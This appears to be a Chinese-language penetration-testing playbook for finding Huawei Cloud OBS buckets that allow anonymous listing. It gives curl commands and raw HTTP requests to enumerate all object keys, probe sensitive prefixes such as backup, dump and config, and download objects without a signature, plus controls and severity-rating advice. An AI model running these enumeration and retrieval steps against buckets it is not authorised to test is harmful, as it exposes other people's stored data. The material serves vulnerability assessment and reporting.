# 华为云 OBS 桶匿名 ListBucket → 全量 Key 枚举 → 对象零签名直取

## 1. 前置条件

- 目标：`https://<BUCKET>.obs.<region>.myhuaweicloud.com`（OBS 原生端点，公网 443）。
- 攻击面：零 OBS AccessKey、零 Query 签名（无 `X-OBS-*`/`Signature`）、零 Cookie、零 Referer。
- 本机若有 TUN / fake-IP / 全局代理：`curl --noproxy '*'`，`requests(trust_env=False, verify=False)`。
  这一条不满足，拿到的可能是代理拦截页，会把结论整体判错。

## 2. 最小判据（一发定生死）

```http
GET /?list-type=2&max-keys=2 HTTP/1.1
Host: <BUCKET>.obs.<region>.myhuaweicloud.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
Accept: */*
Connection: close
```

命中形态：

```http
HTTP/1.1 200 OK
Server: OBS
x-obs-bucket-location: <region>
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<ListBucketResult xmlns="http://obs.myhwclouds.com/doc/2015-06-30/">
  <Name><BUCKET></Name>
  <Prefix></Prefix>
  <NextContinuationToken>VjItQUFBQU...</NextContinuationToken>
  <KeyCount>2</KeyCount>
  <MaxKeys>2</MaxKeys>
  <IsTruncated>true</IsTruncated>
  <Contents><Key>images/</Key><LastModified>...</LastModified><ETag>"d41d8cd98f00b204e9800998ecf8427e"</ETag><Size>0</Size></Contents>
  <Contents><Key>images/logo-1.png</Key><LastModified>...</LastModified><ETag>"78fec081..."</ETag><Size>31185</Size></Contents>
</ListBucketResult>
```

要点：`Server: OBS` + `Content-Type: application/xml` + `<ListBucketResult>` + 真实 `<Key>` 节点。
`<KeyCount>0</KeyCount>` 也算命中（桶可列但空）。

## 3. 一页取全量 Key

```bash
curl -sS -k --noproxy '*' \
  "https://<BUCKET>.obs.ap-southeast-3.myhuaweicloud.com/?list-type=2&max-keys=1000"
```

看 `<IsTruncated>`；为 `true` 时按 `<NextContinuationToken>` 翻页：

```bash
T=$(curl -sS -k --noproxy '*' "https://<BUCKET>/?list-type=2&max-keys=1000" | grep -o '<NextContinuationToken>[^<]*' | cut -d'>' -f2)
curl -sS -k --noproxy '*' "https://<BUCKET>/?list-type=2&max-keys=1000&continuation-token=$T"
```

## 4. 前缀面（判断有没有敏感目录）

```http
GET /?delimiter=%2F HTTP/1.1
Host: <BUCKET>.obs.<region>.myhuaweicloud.com
```

回 `<CommonPrefixes><Prefix>images/</Prefix></CommonPrefixes>` 即只有该一级目录；
再对各前缀加 `?prefix=images/`、`?delimiter=%2F&prefix=templates/` 递归。
值得优先探的前缀：`templates/ email/ mail/ assets/ backup/ backup/ export/ dump/ sql/ config/ env/ upload/ user/`。

## 5. 对象零签名直取（形成完整链）

```bash
curl -sS -k --noproxy '*' -D - -o obj.bin \
  "https://<BUCKET>.obs.<region>.myhuaweicloud.com/images/logo-1.png"
# 200 / Content-Type: image/png / Content-Length 与列举到的 <Size> 一致
```

判据：`Content-Length` 与 `<Size>` 相符即同一对象；对二进制做 `file`/`xxd` 定性。

## 6. 关键对照（避免误判）

| 请求 | 典型结果 | 含义 |
|---|---|---|
| `GET /?list-type=2&max-keys=2` | 200 XML + Key | 匿名 ListBucket 成立 |
| `GET /?acl` | 403 / 263B `<Code>AccessDenied</Code>` | 桶 ACL 本身不可读，**不能反证不可列举** |
| `GET /?policy` | 403 / 263B AccessDenied | 同上 |
| `GET /?versions` | 200，VersionId=null | 未开版本控制（无历史版本可挖） |
| `GET /<random-key>` | 404 NoSuchKey | 对象级与列举可分开 |
| `https://<BUCKET>.obs-website.<region>.myhuaweicloud.com/` | 404 `NoSuchWebsiteConfiguration` | 无静态站第二信道，与列举无关 |
| 同族/同环境另一桶 `/?list-type=2` | 403 AccessDenied | 证明本桶是桶级 ACL 个例漏配 |

## 7. 失败/负控口径

- 403 `AccessDenied`：桶存在但不可列举 → 走对象键枚举（业务键族）而非桶列举。
- 404 `NoSuchBucket`：该 region 下无此桶。换 region 复核，别直接判"权限隐藏"：
  `ap-southeast-1/2/3/4`、`cn-north-4`、`cn-east-3`、`cn-south-1`、`af-south-1`，
  以及 path-style `https://obs.<region>.myhuaweicloud.com/<BUCKET>/`。
- 200 但是 HTML/SPA 首页：静态站回落，不是 ListBucket，必须看 `Content-Type` 和 XML 根节点。
- 200 但 body 里 `<Code>AccessDenied</Code>`（部分厂商 LIST 回 200 + 错误体）：以 body 为准。

## 8. 评级建议

"桶可列举"本身只是 Key 空间可枚举，危害取决于桶内现存对象：
- 含 dump/backup/sql/env/config/模板/临时导出 → 直接升级为数据泄露，按内容定级；
- 仅静态 logo/公开素材 → medium 及以下，报告要写清"当前对象性质"与"未来投放内容的默认可见性"，
  不要仅凭可列举就报高危。